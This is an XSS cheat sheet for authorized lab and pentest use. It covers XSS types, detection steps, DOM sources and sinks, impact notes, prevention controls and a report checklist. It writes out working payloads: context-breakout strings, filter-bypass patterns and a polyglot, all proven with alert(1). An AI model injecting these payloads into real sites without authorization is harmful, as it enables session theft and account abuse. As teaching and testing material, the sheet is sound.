# Cross-Site Scripting (XSS) Cheat Sheet

**WebSleuth** · Web & API Security Cheatsheets

> Use only on authorized targets (your lab, TryHackMe, HackTheBox, or systems you own).

Reference for finding and classifying XSS, with context-aware payloads and prevention notes suitable for engineering reports.

---

## 1. Types

| Type | Where script runs | Typical cause |
|------|-------------------|---------------|
| **Reflected** | Immediate response mirrors input | Search, error messages, URL params |
| **Stored** | Persisted then shown to others | Comments, profiles, tickets |
| **DOM-based** | Client-side JS writes untrusted data into the DOM | `location`, `innerHTML`, fragile sinks |

All three can lead to session theft, account actions, or malware delivery in a victim browser — impact depends on cookie flags, CSP, and app sensitivity.

---

## 2. Detection workflow

1. Map every reflection point (params, headers like `Referer`/`User-Agent`, body fields, file metadata).
2. Submit a unique canary string: `websleuthXSS42`.
3. Locate canary in response / DOM.
4. Identify **context**: HTML body, attribute, JavaScript string, URL, CSS.
5. Break out of that context with the smallest proof (`alert`, `prompt`, or harmless `console.log` in professional labs).
6. Retest with realistic session cookies / CSP present.

**Burp tip:** Proxy history search for canary; use Repeater; DOM XSS may need browser DevTools → Sources / DOM breakpoints.

---

## 3. Minimal proof payloads

Prefer simple proofs in reports; escalate only as needed for impact demo in labs.

```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
"><img src=x onerror=alert(1)>
'><script>alert(1)</script>
```

**DOM / URL-oriented**

```text
javascript:alert(1)
# after a vulnerable sink that assigns location or href carelessly
```

---

## 4. Context breakouts

### HTML body

```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
```

### Attribute (unquoted / quoted)

```html
" onmouseover="alert(1)
' onfocus='alert(1)' autofocus='
" autofocus onfocus="alert(1)
```

### JavaScript string context

```javascript
';alert(1)//
'-alert(1)-'
</script><script>alert(1)</script>
```

### URL / href

```html
javascript:alert(1)
data:text/html,<script>alert(1)</script>
```

### JSON embedded in HTML

If JSON is embedded without proper encoding, break the script block or string carefully — still aim for the smallest reliable proof.

---

## 5. Filter bypass basics (educational)

Filters vary; these are **common lab patterns**, not universal bypasses.

| Filter assumption | Idea |
|-------------------|------|
| Blocks `<script>` | Event handlers: `onerror`, `onload`, `onclick` |
| Strips quotes | Unquoted attributes; whitespace tricks |
| Keyword block `alert` | `prompt(1)`, `confirm(1)`, or encoded forms in labs |
| Case sensitive | `<ScRiPt>` |
| Removes tags once | Nested / broken tags: `<scr<script>ipt>` |
| URL encodes | Double encoding where server decodes twice |

**CSP:** A strong Content-Security-Policy can block inline scripts. Note CSP presence in reports; bypasses (jsonp gadgets, nonce leakage) are advanced and app-specific.

---

## 6. Sources & sinks (DOM XSS)

| Sources (untrusted) | Sinks (dangerous) |
|---------------------|-------------------|
| `location`, `location.hash`, `location.search` | `innerHTML`, `outerHTML` |
| `document.URL`, `document.referrer` | `document.write()` |
| `postMessage` data | `eval`, `setTimeout(string)`, `Function` |
| Storage / cookies if attacker-influenced | jQuery `html()`, `append()` with unsanitized HTML |

**Pattern:** source flows into sink without encoding → DOM XSS.

---

## 7. Polyglots (lab recon)

Useful when context is unclear (may break pages — use politely):

```text
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcLiCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e
```

(Attribution: commonly circulated XSS polyglots; use only on authorized labs.)

---

## 8. Impact notes for reports

| Scenario | Possible impact |
|----------|-----------------|
| Session cookie without `HttpOnly` | Token theft via script |
| `HttpOnly` set | Still UI redress, fake login, CSRF-like actions via XHR with cookies |
| Stored XSS in admin area | Privilege impact |
| DOM XSS in OAuth redirect flows | Token leakage risk |

Always state **preconditions** (victim must open link / visit page).

---

## 9. Prevention

| Control | Guidance |
|---------|----------|
| **Output encoding** | Context-aware (HTML, attr, JS, URL) — e.g. OWASP Java Encoder, appropriate templating auto-escape |
| **CSP** | Default-src / script-src with nonces or hashes; avoid `unsafe-inline` |
| **HttpOnly + Secure + SameSite cookies** | Reduces cookie theft impact |
| **Sanitize HTML** | If rich text required: vetted library (allowlist tags/attrs) |
| **Avoid dangerous sinks** | Prefer `textContent` over `innerHTML` |
| **Validate on input** | Defense in depth; encoding on output is essential |

---

## 10. Reporting checklist

- [ ] Type: reflected / stored / DOM
- [ ] Entry point & sink
- [ ] Payload & browser used
- [ ] Screenshot / video (lab)
- [ ] Impact & preconditions
- [ ] Fix: encoding + CSP + cookie flags as applicable

---

Made by Shadow Mimo · Follow me on TryHackMe & HackTheBox
